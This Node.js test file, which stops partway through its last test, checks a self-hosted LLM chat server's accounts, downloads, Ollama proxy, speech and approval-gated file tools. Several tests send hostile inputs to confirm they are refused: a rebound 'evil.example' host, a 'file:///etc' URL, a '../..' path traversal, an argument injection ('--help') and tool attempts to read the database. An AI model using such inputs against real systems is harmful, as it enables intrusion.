import assert from 'node:assert/strict';
import { execFile } from 'node:child_process';
import { createHash, randomBytes } from 'node:crypto';
import { once } from 'node:events';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, realpathSync, rmSync, statSync, writeFileSync } from 'node:fs';
import { statfs } from 'node:fs/promises';
import { Agent, createServer, request } from 'node:http';
import { tmpdir } from 'node:os';
import { basename, join } from 'node:path';
import { DatabaseSync } from 'node:sqlite';
import { after, mock, test } from 'node:test';
import { setTimeout as sleep } from 'node:timers/promises';
import { promisify } from 'node:util';
import { lines } from '../public/lines.js';

const weights = randomBytes(300_000);
const sha = (b) => createHash('sha256').update(b).digest('hex');
const ranges = [];
let drops = 0; // how many responses to cut off halfway

// Stands in for Hugging Face.
const hub = createServer(async (req, res) => {
  if (req.url.startsWith('/api/models/me/tiny/tree')) {
    const file = (path, oid = sha(weights)) => ({ path, size: weights.length, lfs: { oid } });
    return res.end(JSON.stringify([file('tiny-Q4_K_M.gguf'), file('tiny-Q8_0.gguf', 'wrong'), { path: 'README.md', size: 3 }]));
  }
  ranges.push(req.headers.range);
  const start = Number(/bytes=(\d+)-/.exec(req.headers.range ?? '')?.[1] ?? 0);
  res.writeHead(start ? 206 : 200);
  if (drops-- > 0) {
    res.write(weights.subarray(start, start + 100_000));
    const part = join(data, 'resume.gguf.part');
    for (let i = 0; i < 500 && !(existsSync(part) && statSync(part).size === 100_000); i++) await sleep(10); // or a busy computer has saved nothing yet
    return res.destroy();
  }
  res.end(weights.subarray(start));
}).listen(0, '127.0.0.1');
await once(hub, 'listening');

const data = mkdtempSync(join(tmpdir(), 'titanium-'));
Object.assign(process.env, { TITANIUM_DATA: data, PORT: '0', HF_ENDPOINT: `http://127.0.0.1:${hub.address().port}` });
// A database from the first release, which had no params columns.
const old = new DatabaseSync(join(data, 'titanium.db'));
old.exec(`
  CREATE TABLE users (id INTEGER PRIMARY KEY, name TEXT NOT NULL, email TEXT NOT NULL UNIQUE, password TEXT NOT NULL, role TEXT NOT NULL, api_key TEXT UNIQUE);
  CREATE TABLE chats (id INTEGER PRIMARY KEY, user_id INTEGER NOT NULL REFERENCES users ON DELETE CASCADE, title TEXT NOT NULL, model TEXT NOT NULL, updated INTEGER NOT NULL);
  INSERT INTO users VALUES (1, 'Old', 'old@example.test', 'x:y', 'admin', NULL);
  INSERT INTO chats VALUES (7, 1, 'Kept', 'm', 5);`);
old.close();
const { server } = await import('../server.js');
const { groupVariants } = await import('../lib/models.js');
const { download } = await import('../lib/download.js');
const { engine } = await import('../lib/engine.js');
const { emptyOllama } = await import('../lib/ollama.js');
const { summaryRequest } = await import('../lib/compact.js');
const { cleanParams, thinkingOptions } = await import('../lib/params.js');
const { MAX_BYTES, isQuiet, localLanguage, speech, wav } = await import('../lib/speech.js');
const { db, saveSetting } = await import('../lib/db.js');
const kept = db.prepare('SELECT title, params FROM chats WHERE id = 7').get();
saveSetting('ollamaUrl', 'http://127.0.0.1:9'); // never the real Ollama on this computer: starting a model empties it
db.exec('DELETE FROM users'); // so the first account below becomes admin
if (!server.listening) await once(server, 'listening');
const base = `http://localhost:${server.address().port}`;

after(() => {
  server.close();
  server.closeAllConnections();
  hub.close();
  hub.closeAllConnections();
  db.close();
  rmSync(data, { recursive: true, force: true });
});

const call = (cookie, method, path, body, headers = {}) => fetch(base + path, {
  method, headers: { cookie: cookie ?? '', ...headers }, body: body && JSON.stringify(body),
});
async function join_(name) {
  const res = await call(null, 'POST', '/api/signup', { name, email: `${name}@example.test`, password: 'correct horse' });
  assert.equal(res.status, 200);
  assert.match(res.headers.get('set-cookie'), /HttpOnly; SameSite=Strict/);
  return res.headers.get('set-cookie').split(';')[0];
}
const admin = await join_('ada');
const closed = await call(null, 'POST', '/api/signup', { name: 'Eve', email: 'eve@example.test', password: 'correct horse' });
await call(admin, 'POST', '/api/settings', { signups: 1 });
const user = await join_('bob');
const state = async (who) => (await call(who, 'GET', '/api/state')).json();
async function settled(id) {
  for (;;) {
    const model = (await state(admin)).models.find((m) => m.id === id);
    if (!/downloading|verifying/.test(model.status)) return model;
    await sleep(20);
  }
}

test('an older database keeps its chats and gains the new columns', () => {
  assert.deepEqual({ ...kept }, { title: 'Kept', params: '{}' });
});

test('chat settings are checked and thinking levels follow the model', () => {
  assert.deepEqual(cleanParams({ thinking: 'auto', system: ' ', temperature: 0, top_k: null, junk: 1 }), { temperature: 0 });
  for (const bad of [{ temperature: 3 }, { temperature: '1' }, { top_k: 1.5 }, { seed: NaN }, { thinking: 'toString' }]) {
    assert.throws(() => cleanParams(bad), { status: 400 }, JSON.stringify(bad));
  }
  const levels = { reasoning_effort_levels: ['low', 'high'], reasoning_effort_rejected: ['none'] };
  assert.deepEqual(thinkingOptions(undefined, levels), {});
  assert.deepEqual(thinkingOptions('off', {}), { reasoning_effort: 'none' });
  assert.deepEqual(thinkingOptions('off', levels), { thinking_budget_tokens: 0 });
  assert.deepEqual(thinkingOptions('low', levels), { reasoning_effort: 'low' });
  assert.deepEqual(thinkingOptions('medium', levels), { thinking_budget_tokens: 2048 });
  assert.deepEqual(thinkingOptions('high', {}), {});
});

test('changing the password needs the old one and signs out other browsers', async () => {
  const here = await join_('kim');
  const there = (await call(null, 'POST', '/api/signin', { email: 'kim@example.test', password: 'correct horse' })).headers.get('set-cookie').split(';')[0];
  assert.equal((await call(here, 'POST', '/api/password', { current: 'wrong one', password: 'new password' })).status, 400);
  assert.equal((await call(there, 'GET', '/api/state')).status, 200);
  assert.equal((await call(here, 'POST', '/api/password', { current: 'correct horse', password: 'new password' })).status, 200);
  assert.equal((await call(here, 'GET', '/api/state')).status, 200);
  assert.equal((await call(there, 'GET', '/api/state')).status, 401);
});

test('computer settings are for the admin and are remembered', async () => {
  assert.equal((await call(user, 'POST', '/api/settings', { context: 32768, keepMinutes: 0 })).status, 403);
  assert.equal((await call(admin, 'POST', '/api/settings', { context: 5, keepMinutes: 0 })).status, 400);
  assert.equal((await call(admin, 'POST', '/api/settings', { context: 32768, keepMinutes: 0 })).status, 200);
  const { settings } = await state(user);
  assert.deepEqual([settings.context, settings.keepMinutes], [32768, 0]);
  assert.equal((await call(admin, 'POST', '/api/settings', { phoneHost: 'evil.example' })).status, 400);
  assert.equal((await call(admin, 'POST', '/api/settings', { ollamaUrl: 'file:///etc' })).status, 400);
});

test('the first account is admin and the next is not', async () => {
  assert.equal((await state(admin)).user.role, 'admin');
  assert.equal((await state(user)).user.role, 'user');
  for (const [method, path] of [['POST', '/api/engine'], ['POST', '/api/models'], ['DELETE', '/api/models?id=x'], ['POST', '/api/unload'], ['POST', '/api/speech'], ['POST', '/api/ollama'], ['POST', '/api/phone'],
    ['GET', '/api/phone'], ['GET', '/api/users'], ['POST', '/api/users'], ['POST', '/api/users/role'], ['POST', '/api/users/password'], ['DELETE', '/api/users?id=1'],
    ['GET', '/api/backup'], ['GET', '/api/analytics']]) {
    assert.equal((await call(user, method, path, method === 'POST' ? {} : undefined)).status, 403, path);
  }
});

test('sign in needs the right password and locks after ten failures', async () => {
  assert.equal((await call(null, 'GET', '/api/state')).status, 401);
  const attempt = (password) => call(null, 'POST', '/api/signin', { email: 'BOB@example.test', password });
  assert.equal((await attempt('correct horse')).status, 200);
  for (let i = 0; i < 10; i++) assert.equal((await attempt('wrong')).status, 401);
  assert.equal((await attempt('correct horse')).status, 429);
});

test('signing out ends the session', async () => {
  const cookie = await join_('eve');
  await call(cookie, 'POST', '/api/signout');
  assert.equal((await call(cookie, 'GET', '/api/state')).status, 401);
});

test('other sites and rebound host names are refused', async () => {
  assert.equal((await call(admin, 'POST', '/api/unload', {}, { origin: 'http://localhost:5173' })).status, 403);
  const req = request({ port: server.address().port, host: '127.0.0.1', path: '/api/setup', headers: { host: 'evil.example' } }).end();
  const [res] = await once(req, 'response');
  res.resume();
  assert.equal(res.statusCode, 403);
});

test('variants: shards are one download, helper files are skipped, clashing labels stay unique', () => {
  const f = (path) => ({ path, size: 10, lfs: { oid: path } });
  const got = groupVariants('a/b', [
    f('big-Q8_0-00002-of-00002.gguf'), f('big-Q8_0-00001-of-00002.gguf'), f('mmproj-F16.gguf'),
    f('MTP/mtp-big-Q4_0.gguf'), f('eagle3-big-BF16.gguf'),
    f('one-UD-Q4_K_XL.gguf'), f('x-Q5_K_M.gguf'), f('y-Q5_K_M.gguf'),
  ]);
  assert.deepEqual(got.map((v) => v.id).sort(), ['a/b:Q8_0', 'a/b:UD-Q4_K_XL', 'a/b:x-Q5_K_M', 'a/b:y-Q5_K_M']);
  const big = got.find((v) => v.label === 'Q8_0');
  assert.equal(big.size, 30);
  assert.deepEqual(big.files.map((x) => x.path), ['big-Q8_0-00001-of-00002.gguf', 'big-Q8_0-00002-of-00002.gguf', 'mmproj-F16.gguf']);
  const eyes = (...paths) => groupVariants('a/b', ['m-Q4_K_M.gguf', ...paths].map(f))[0].files[1]?.path;
  assert.deepEqual([eyes(), eyes('m.mmproj-Q8_0.gguf', 'm.mmproj-f16.gguf'), eyes('mmproj-F32.gguf', 'mmproj-BF16.gguf'), eyes('old/mmproj-F16.gguf', 'mmproj-Q8_0.gguf')],
    [undefined, 'm.mmproj-f16.gguf', 'mmproj-BF16.gguf', 'mmproj-Q8_0.gguf']);
  assert.match(big.files[0].path, /00001-of/);
  assert.deepEqual(groupVariants('a/b', [f('big-Q8_0-00001-of-00002.gguf')]), []); // half a model cannot run
  const alike = groupVariants('a/b', [f('m-Q4_K_M.gguf'), f('sub/m-Q4_K_M.gguf'), f('m-Q4_K_M-00001-of-00001.gguf')]);
  assert.equal(new Set(alike.map((v) => v.id)).size, alike.length);
});

test('a dropped download resumes where it stopped', async () => {
  drops = 1;
  ranges.length = 0;
  const dest = join(data, 'resume.gguf');
  await download(`${process.env.HF_ENDPOINT}/file`, dest, { size: weights.length, sha256: sha(weights), onProgress() {}, retryMs: 1 });
  assert.deepEqual(ranges, [undefined, 'bytes=100000-']);
  assert.deepEqual(readFileSync(dest), weights);
});

test('a finished download is usable and a damaged one is rejected', async () => {
  assert.equal((await call(admin, 'POST', '/api/models', { repo: 'me/tiny', id: 'me/tiny:Q4_K_M' })).status, 202);
  assert.equal((await settled('me/tiny:Q4_K_M')).status, 'ready');
  await call(admin, 'POST', '/api/models', { repo: 'me/tiny', id: 'me/tiny:Q8_0' });
  const bad = await settled('me/tiny:Q8_0');
  assert.equal(bad.status, 'error');
  assert.match(bad.error, /damaged/);
  assert.equal((await call(admin, 'DELETE', `/api/models?id=${encodeURIComponent('me/tiny:Q8_0')}`)).status, 200);
  assert.equal((await call(admin, 'DELETE', `/api/models?id=${encodeURIComponent('../..')}`)).status, 404);
});

test('chat streams, is saved, sends history, and stays private', async () => {
  const seen = [];
  let released = 0;
  const llama = createServer(async (req, res) => {
    let body = '';
    for await (const c of req) body += c;
    seen.push(JSON.parse(body));
    if (seen.length === 3) return res.writeHead(400).end(JSON.stringify({ error: { type: 'exceed_context_size_error', message: 'x' } }));
    const delta = (d) => `data: ${JSON.stringify({ choices: [{ delta: d }] })}\n\n`;
    res.end(`${delta({ reasoning_content: 'hmm' })}${delta({ content: 'Hej ' })}${delta({ content: 'æøå' })}data: [DONE]\n\n`);
  }).listen(0, '127.0.0.1');
  await once(llama, 'listening');
  mock.method(engine, 'acquire', async () => ({ url: `http://127.0.0.1:${llama.address().port}`, key: 'k', caps: {}, release: () => released++ }));
  const model = 'me/tiny:Q4_K_M';
  try {
    const first = await call(user, 'POST', '/api/chat', { model, content: 'Hi', params: { system: 'Be kind', thinking: 'low', temperature: 0.5 } });
    const chatId = Number(first.headers.get('x-chat-id'));
    const parts = (await first.text()).trim().split('\n').map((l) => JSON.parse(l));
    assert.equal(parts.map((p) => p.text ?? '').join(''), 'Hej æøå');

    assert.deepEqual(seen[0].messages[0], { role: 'system', content: 'Be kind' });
    assert.equal(seen[0].temperature, 0.5);
    assert.equal(seen[0].thinking_budget_tokens, 512);
    const { params } = await (await call(user, 'GET', `/api/chat?id=${chatId}`)).json();
    assert.deepEqual(params, { thinking: 'low', system: 'Be kind', temperature: 0.5 });

    await (await call(user, 'POST', '/api/chat', { chatId, model, content: 'More' })).text();
    assert.deepEqual(seen[1].messages, [{ role: 'user', content: 'Hi' }, { role: 'assistant', content: 'Hej æøå' }, { role: 'user', content: 'More' }]);

    const tooLong = await call(user, 'POST', '/api/chat', { chatId, model, content: 'Again' });
    assert.match((await tooLong.json()).error.message, /longer than the model can read/);
    const saved = await (await call(user, 'GET', `/api/chat?id=${chatId}`)).json();
    assert.equal(saved.messages.length, 4);
    assert.equal(saved.messages[1].reasoning, 'hmm');
    assert.equal(released, 3);

    assert.equal((await call(admin, 'GET', `/api/chat?id=${chatId}`)).status, 404);
    assert.equal((await call(admin, 'DELETE', `/api/chat?id=${chatId}`)).status, 404);
    assert.equal((await call(admin, 'POST', '/api/chat', { chatId, model, content: 'x' })).status, 404);

    await call(admin, 'DELETE', '/api/chats'); // deletes only the admin's own
    assert.equal((await (await call(user, 'GET', '/api/chats')).json()).length, 1);

    assert.equal((await call(user, 'GET', '/v1/models')).status, 401); // a cookie is not an API key
    const { key } = await (await call(user, 'POST', '/api/key')).json();
    const auth = { authorization: `Bearer ${key}` };
    assert.equal((await (await call(null, 'GET', '/v1/models', undefined, auth)).json()).data[0].id, model);
    const raw = await call(null, 'POST', '/v1/chat/completions', { model, stream: true, messages: [] }, auth);
    assert.match(await raw.text(), /data: \[DONE\]/);
  } finally {
    mock.restoreAll();
    llama.close();
  }
});

test('strangers cannot create accounts unless the admin allows it', () => {
  assert.equal(closed.status, 403);
});

test('the admin manages other people but never their own access', async () => {
  const list = async () => (await call(admin, 'GET', '/api/users')).json();
  assert.equal((await call(admin, 'POST', '/api/users', { name: 'Zoe', email: 'zoe@example.test', password: 'correct horse' })).status, 200);
  const zoe = (await list()).find((u) => u.name === 'Zoe');
  const me = (await list()).find((u) => u.role === 'admin');
  const signIn = (password) => call(null, 'POST', '/api/signin', { email: 'zoe@example.test', password });
  const cookie = (await signIn('correct horse')).headers.get('set-cookie').split(';')[0];
  await call(admin, 'POST', '/api/users/password', { id: zoe.id, password: 'changed by admin' });
  assert.equal((await call(cookie, 'GET', '/api/state')).status, 401);
  assert.equal((await signIn('changed by admin')).status, 200);
  await call(admin, 'POST', '/api/users/role', { id: zoe.id, admin: true });
  assert.equal((await list()).find((u) => u.id === zoe.id).role, 'admin');
  assert.equal((await call(admin, 'DELETE', `/api/users?id=${me.id}`)).status, 400);
  assert.equal((await call(admin, 'POST', '/api/users/role', { id: me.id, admin: false })).status, 400);
  assert.equal((await call(admin, 'DELETE', `/api/users?id=${zoe.id}`)).status, 200);
  assert.equal((await list()).some((u) => u.id === zoe.id), false);
});

test('Ollama models are listed, answer, and are not touched when removed', async () => {
  const seen = [];
  const ollama = createServer(async (req, res) => {
    let body = '';
    for await (const c of req) body += c;
    body = body && JSON.parse(body);
    if (req.url === '/api/tags') return res.end(JSON.stringify({ models: [{ name: 'big:9b', size: 9e9 }, { name: 'embed:1b', size: 1e9 }] }));
    if (req.url === '/api/show') return res.end(JSON.stringify({ capabilities: [body.model === 'big:9b' ? 'completion' : 'embedding'] }));
    if (req.url === '/api/ps') return res.end('{"models":[]}');
    seen.push([req.url, body]);
    if (req.url !== '/api/chat') return res.end('{"proxied":true}');
    if (body.think) return res.writeHead(400).end('{"error":"\\"big:9b\\" does not support thinking"}');
    res.end(`${JSON.stringify({ message: { thinking: 'hm' } })}\n${JSON.stringify({ message: { content: 'Hej' } })}\n${JSON.stringify({ message: { content: '' }, done: true, eval_count: 42 })}\n`);
  }).listen(0, '127.0.0.1');
  await once(ollama, 'listening');
  const id = 'ollama/big:9b';
  const ids = async () => (await state(admin)).models.map((m) => m.id);
  try {
    await call(admin, 'POST', '/api/settings', { ollamaUrl: `http://127.0.0.1:${ollama.address().port}`, context: 8192, keepMinutes: 5 });
    assert.deepEqual(await (await call(admin, 'POST', '/api/ollama')).json(), { count: 1 });
    const cookie = await join_('lis');
    const res = await call(cookie, 'POST', '/api/chat', { model: id, content: 'Hi', params: { thinking: 'high', max_tokens: 9, temperature: 1 } });
    assert.equal(await res.text(), '{"reasoning":"hm"}\n{"text":"Hej"}\n');
    assert.equal(seen.length, 2); // asked again without thinking
    const [, sent] = seen[1];
    assert.deepEqual([sent.model, sent.keep_alive, sent.think, sent.options], ['big:9b', '5m', undefined, { temperature: 1, num_ctx: 8192, num_predict: 9 }]);
    assert.deepEqual(await (await call(cookie, 'GET', '/api/usage')).json(), [{ user: 'lis', model: id, answers: 1, tokens: 42 }]);

    const { key } = await (await call(cookie, 'POST', '/api/key')).json();
    await call(null, 'POST', '/v1/chat/completions', { model: id, messages: [] }, { authorization: `Bearer ${key}` });
    assert.deepEqual(seen.at(-1), ['/v1/chat/completions', { model: 'big:9b', messages: [] }]);

    await call(admin, 'DELETE', `/api/models?id=${encodeURIComponent(id)}`);
    assert.equal((await ids()).includes(id), false);
    assert.equal(seen.length, 3); // Ollama itself was told nothing
    ollama.close();
    ollama.closeAllConnections();
    const down = await call(admin, 'POST', '/api/ollama');
    assert.match((await down.json()).error.message, /Ollama does not answer/);
  } finally {
    ollama.close();
  }
});

test('archived chats leave the list, and exports hold only your own', async () => {
  const cookie = await join_('mia');
  const mia = db.prepare(`SELECT id FROM users WHERE name = 'mia'`).get().id;
  const chat = Number(db.prepare(`INSERT INTO chats (user_id, title, model, updated) VALUES (?, 'Secret plan', 'm', 5)`).run(mia).lastInsertRowid);
  const titles = async (query = '') => (await (await call(cookie, 'GET', `/api/chats${query}`)).json()).map((c) => c.title);
  assert.equal((await call(user, 'POST', `/api/chat/archive?id=${chat}`, { archived: true })).status, 404);
  await call(cookie, 'POST', `/api/chat/archive?id=${chat}`, { archived: true });
  assert.deepEqual([await titles(), await titles('?archived')], [[], ['Secret plan']]);
  assert.match(await (await call(cookie, 'GET', '/api/export')).text(), /Secret plan/);
  assert.doesNotMatch(await (await call(user, 'GET', '/api/export')).text(), /Secret plan/);
  const backup = Buffer.from(await (await call(admin, 'GET', '/api/backup')).arrayBuffer());
  assert.equal(backup.subarray(0, 15).toString(), 'SQLite format 3');
});

test('the phone address works only while it is on, over https, with a Secure cookie', async () => {
  const host = 'pc.tail1234.ts.net';
  const visit = async (origin) => {
    const req = request({ port: server.address().port, host: '127.0.0.1', method: 'POST', path: '/api/signin', headers: { host, ...(origin && { origin }) } });
    req.end(JSON.stringify({ email: 'ada@example.test', password: 'correct horse' }));
    const [res] = await once(req, 'response');
    res.resume();
    return res;
  };
  assert.equal((await visit()).statusCode, 403);
  saveSetting('phoneHost', host);
  const ok = await visit(`https://${host}`);
  assert.equal(ok.statusCode, 200);
  assert.match(ok.headers['set-cookie'][0], /; Secure$/);
  assert.equal((await visit('https://evil.example')).statusCode, 403);
  saveSetting('phoneHost', '');
  assert.equal((await visit(`https://${host}`)).statusCode, 403);
});

test('recordings: silence is dropped, size and access are checked', async () => {
  const tone = Buffer.alloc(32_000);
  for (let i = 0; i < 16_000; i++) tone.writeInt16LE(Math.round(3000 * Math.sin(i / 10)), i * 2);
  assert.deepEqual([isQuiet(Buffer.alloc(32_000)), isQuiet(tone), isQuiet(Buffer.concat([Buffer.alloc(32_001), tone]))], [true, false, false]);
  const file = wav(tone);
  assert.deepEqual([file.toString('latin1', 0, 4), file.readUInt32LE(4), file.readUInt32LE(24), file.readUInt32LE(40), file.length], ['RIFF', 32_036, 16_000, 32_000, 32_044]);

  assert.deepEqual(['en-DK', 'da', 'en-US', 'nb-NO', 'en-IS'].map((l) => localLanguage(l)), ['da', 'da', 'en', 'no', 'auto']);

  const hear = (cookie, body, language = 'da') => fetch(`${base}/api/hear?language=${language}`, { method: 'POST', headers: { cookie }, body });
  assert.equal((await hear('', tone)).status, 401);
  assert.equal((await hear(user, tone)).status, 409);
  speech.status = 'ready';
  assert.equal((await hear(user, tone, '--help')).status, 400);
  assert.deepEqual(await (await hear(user, Buffer.alloc(32_000))).json(), { text: '' });
  assert.equal((await hear(user, Buffer.alloc(MAX_BYTES + 2))).status, 413);
  speech.status = 'missing';
});

test('strangers from the internet are limited without locking the owner out', async () => {
  const host = 'pc.tail1234.ts.net';
  const visit = async (path, { password, own } = {}) => {
    const req = request({ port: server.address().port, host: '127.0.0.1', method: password ? 'POST' : 'GET', path, headers: { host, ...(own && { 'tailscale-user-login': 'me@example.test' }) } });
    req.end(password && JSON.stringify({ name: 'Mal', email: 'ada@example.test', password }));
    const [res] = await once(req, 'response');
    let body = '';
    for await (const c of res) body += c;
    return { status: res.statusCode, body };
  };
  saveSetting('phoneHost', host);
  saveSetting('signups', 1);
  try {
    assert.equal(JSON.parse((await visit('/api/setup')).body).signups, false);
    assert.equal(JSON.parse((await visit('/api/setup', { own: true })).body).signups, true);
    assert.equal((await visit('/api/signup', { password: 'long enough 1' })).status, 403);
    const burst = await Promise.all(Array.from({ length: 8 }, () => visit('/api/signin', { password: 'wrong' })));
    assert.ok(burst.some((r) => /busy/.test(r.body)));
    for (let i = 0; i < 10; i++) await visit('/api/signin', { password: 'wrong' });
    assert.match((await visit('/api/signin', { password: 'correct horse' })).body, /15 minutes/);
    assert.equal((await visit('/api/signin', { password: 'correct horse', own: true })).status, 200);
    assert.equal((await call(null, 'POST', '/api/signin', { email: 'ada@example.test', password: 'correct horse' })).status, 200);
  } finally {
    saveSetting('phoneHost', '');
    saveSetting('signups', 0);
  }
});

test('models bigger than memory go to colibrì, all others to llama.cpp', async () => {
  const { architectureOf, colibriCommand } = await import('../lib/colibri.js');
  const gguf = (architecture) => {
    const text = (s) => { const n = Buffer.alloc(8); n.writeBigUInt64LE(BigInt(s.length)); return Buffer.concat([n, Buffer.from(s)]); };
    const head = Buffer.alloc(24);
    head.write('GGUF');
    return Buffer.concat([head, text('general.architecture'), Buffer.from([8, 0, 0, 0]), text(architecture), Buffer.alloc(99)]);
  };
  const folder = join(data, 'models', 'big');
  mkdirSync(join(folder, 'colibri'), { recursive: true });
  writeFileSync(join(folder, 'colibri', 'gguf.json'), '{}'); // already prepared
  mkdirSync(join(data, 'colibri', 'v2.4.0'), { recursive: true });
  const file = join(folder, 'big-00001-of-00002.gguf');
  writeFileSync(file, gguf('glm5-next'));
  assert.equal(architectureOf(file), 'glm5-next');
  const command = (gpus = []) => colibriCommand('a/b:Q2', file, gpus, 4096, 1234, 'secret');
  const vast = [{ memory: 1e6 }];
  assert.equal(await command(vast), undefined); // small enough
  const huge = [{ memory: -1e15 }]; // stands in for a computer with too little memory
  assert.equal(await command(huge), undefined); // colibrì is not installed
  writeFileSync(join(data, 'colibri', 'v2.4.0', 'coli'), '');
  const { args, env } = await command(huge);
  assert.deepEqual([args[args.indexOf('--host') + 1], args[args.indexOf('--ctx') + 1], args[args.indexOf('--model-id') + 1], env.COLI_API_KEY, args.includes('secret')], ['127.0.0.1', '4096', 'a/b:Q2', 'secret', false]);
  writeFileSync(file, gguf('llama'));
  assert.equal(await command(huge), undefined); // colibrì cannot stream it
});

test('downloads follow redirects without passing the token to another server', async () => {
  const got = [];
  const files = createServer((req, res) => { got.push(req.headers.authorization); res.end('hello'); }).listen(0, '127.0.0.1');
  await once(files, 'listening');
  const front = createServer((req, res) => { got.push(req.headers.authorization); res.writeHead(302, { location: `http://127.0.0.1:${files.address().port}/f` }).end(); }).listen(0, '127.0.0.1');
  await once(front, 'listening');
  const dest = join(data, 'redirected');
  await download(`http://127.0.0.1:${front.address().port}/f`, dest, { size: 5, sha256: sha('hello'), headers: { authorization: 'Bearer secret' }, onProgress() {} });
  assert.deepEqual([readFileSync(dest, 'utf8'), got], ['hello', ['Bearer secret', undefined]]);
  for (const s of [files, front]) { s.close(); s.closeAllConnections(); }
});

test('thinking levels for Ollama: the model\'s own, or a cap on the reasoning', async () => {
  const { askOllama, ollamaLevel } = await import('../lib/ollama.js');
  const levels = (values) => ['off', 'low', 'medium', 'high'].map((l) => ollamaLevel(l, values));
  assert.deepEqual(levels([false, 'off', 'low', 'high', 'xhigh']), [false, 'low', 'high', 'xhigh']);
  assert.deepEqual(levels(['low', 'medium', 'high', 'max']), [false, 'low', 'medium', 'high']);
  assert.deepEqual(levels([false, true]), [false, true, true, true]);
  assert.deepEqual(levels(), [false, true, true, true]);

  const seen = [];
  let stopped = false;
  const ollama = createServer(async (req, res) => {
    let body = '';
    for await (const c of req) body += c;
    body = JSON.parse(body);
    if (req.url === '/api/show') return res.end(body.model === 'own' ? '{"thinking":{"values":[false,"low","high"]}}' : '{}');
    seen.push(body);
    if (!body.think) return res.end('{"message":{"content":"42"}}\n{"done":true,"eval_count":3}\n');
    res.on('close', () => { stopped = true; });
    for (let i = 0; !stopped; i++) { // would think for ever
      res.write(`{"message":{"thinking":"w${i} "}}\n`);
      if (i % 50 === 0) await sleep(1);
    }
  }).listen(0, '127.0.0.1');
  await once(ollama, 'listening');
  saveSetting('ollamaUrl', `http://127.0.0.1:${ollama.address().port}`);
  try {
    for (const [model, think] of [['m', true], ['own', 'low']]) {
      seen.length = 0;
      stopped = false;
      const { answer, parts } = await askOllama(`ollama/${model}`, [{ role: 'user', content: 'Why?' }], { thinking: 'low', max_tokens: 600 }, new AbortController().signal);
      let text = '', reasoning = 0, tokens;
      for await (const p of parts(answer.body)) { text += p.text ?? ''; if (p.reasoning) reasoning++; tokens = p.tokens ?? tokens; }
      assert.deepEqual([text, reasoning, tokens, seen.map((b) => b.think)], ['42', 512, 515, [think, false]]);
      assert.match(seen[1].messages[0].content, /^Why\?[^]*w511/);
      assert.equal(seen[1].options.num_predict, 88);
      await sleep(50);
      assert.equal(stopped, true);
    }
  } finally {
    stopped = true;
    ollama.close();
    ollama.closeAllConnections();
  }
});

test('computer tools ask before files are made or deleted, obey a refusal, and stay closed to strangers', async () => {
  const { loadTools, reply, useTool } = await import('../lib/tools.js');
  const tools = await loadTools(true);
  const file = join(mkdtempSync(join(tmpdir(), 'titanium-tools-')), 'a.txt');
  const asked = [];
  const use = (name, args, choice, set = {}) => useTool(set.tools ?? tools, { name, args }, { userId: 1, signal: new AbortController().signal,
    tell: ({ ask }) => { asked.push(name); assert.equal(reply(ask.id, 2, 'yes'), false); reply(ask.id, 1, choice); } });
  assert.match((await use('write_file', { path: file, content: 'one two' }, 'no')).text, /refused/);
  assert.throws(() => readFileSync(file));
  await use('write_file', { path: file, content: 'one two' }, 'yes');
  await use('edit_file', { path: file, old: 'two', new: '$& three' }, 'yes');
  assert.equal(readFileSync(file, 'utf8'), 'one $& three');
  assert.deepEqual(asked, ['write_file', 'write_file']); // changing a file needs no question
  assert.match((await use('read_file', { path: file })).text, /three/);
  assert.equal(asked.length, 2);
  assert.match((await use('read_file', { path: join(data, 'titanium.db') }, 'yes')).text, /closed to tools/);
  assert.match((await use('delete_file', { path: tmpdir() }, 'yes')).text, /cannot be deleted/);
  await use('make_tool', { name: 'add_up', description: 'Adds', parameters: { a: 'first', b: 'second' }, code: 'return Number(args.a) + Number(args.b);' }, 'yes');
  assert.equal((await use('add_up', { a: '2', b: '3' }, 'yes', { tools: await loadTools(true) })).text.trim(), '5');

  const code = `const { writeFileSync } = await import('node:fs'); writeFileSync(args.p, 'made'); return 'ok';`;
  const made = join(file, '..', 'made.txt');
  await use('make_tool', { name: 'maker', description: 'Makes', parameters: { p: 'path' }, code }, 'yes');
  const count = asked.length;
  assert.match((await use('maker', { p: made }, 'yes', { tools: await loadTools(true) })).text, /It failed[\s\S]*ERR_ACCESS_DENIED/); // no question, and no file
  assert.equal(asked.length, count);
  await use('make_tool', { name: 'maker', description: 'Makes', parameters: { p: 'path' }, code, changes_files: true }, 'yes');
  assert.match((await use('maker', { p: made }, 'no', { tools: await loadTools(true) })).text, /refused/);
  assert.throws(() => readFileSync(made));
  await use('maker', { p: made }, 'yes', { tools: await loadTools(true) });
  assert.equal(readFileSync(made, 'utf8'), 'made');

  // The whole way: the model calls a tool, the admin allows it, and the model reads the result.
  const seen = [];
  const ollama = createServer(async (req, res) => {
    let body = '';
    for await (const c of req) body += c;
    seen.push(JSON.parse(body));
    res.end(seen.length === 1
      ? `${JSON.stringify({ message: { content: '', tool_calls: [{ function: { name: 'write_file', arguments: { path: file, content: 'x' } } }] } })}\n{"done":true,"eval_count":4}\n`
      : '{"message":{"content":"It says x."}}\n{"done":true,"eval_count":3}\n');
  }).listen(0, '127.0.0.1');
  await once(ollama, 'listening');
  saveSetting('ollamaUrl', `http://127.0.0.1:${ollama.address().port}`);
  const { run } = await import('../lib/db.js');
  run(`INSERT OR REPLACE INTO models VALUES ('ollama/m', 'ollama', '[]', 1, 'ready', NULL)`);
  try {
    const body = { model: 'ollama/m', content: 'Read it', params: { tools: true } };
    assert.equal((await call(user, 'POST', '/api/chat', body)).status, 403);
    const res = await call(admin, 'POST', '/api/chat', body);
    let text = '';
    for await (const line of lines(res.body)) {
      const part = JSON.parse(line);
      text += part.text ?? '';
      if (!part.ask) continue;
      assert.equal((await call(user, 'POST', '/api/tool', { id: part.ask.id, choice: 'yes' })).status, 404); // refused, and the question stays open
      assert.equal((await call(admin, 'POST', '/api/tool', { id: part.ask.id, choice: 'yes' })).status, 200);
    }
    assert.equal(text, 'It says x.');
    assert.deepEqual(seen[1].messages.at(-1), { role: 'tool', content: 'Saved.', tool_name: 'write_file' });
  } finally {
    ollama.close();
    ollama.closeAllConnections();
    rmSync(join(file, '..'), { recursive: true });
  }
});

test('a window becomes numbers the model can choose, and the chat itself stays out', async () => {
  const { describeScreen } = await import('../lib/screen.js');
  const item = (kind, name, more) => ({ kind, name, value: '', x: 50, y: 20, secret: false, enabled: true, on: false, ...more });
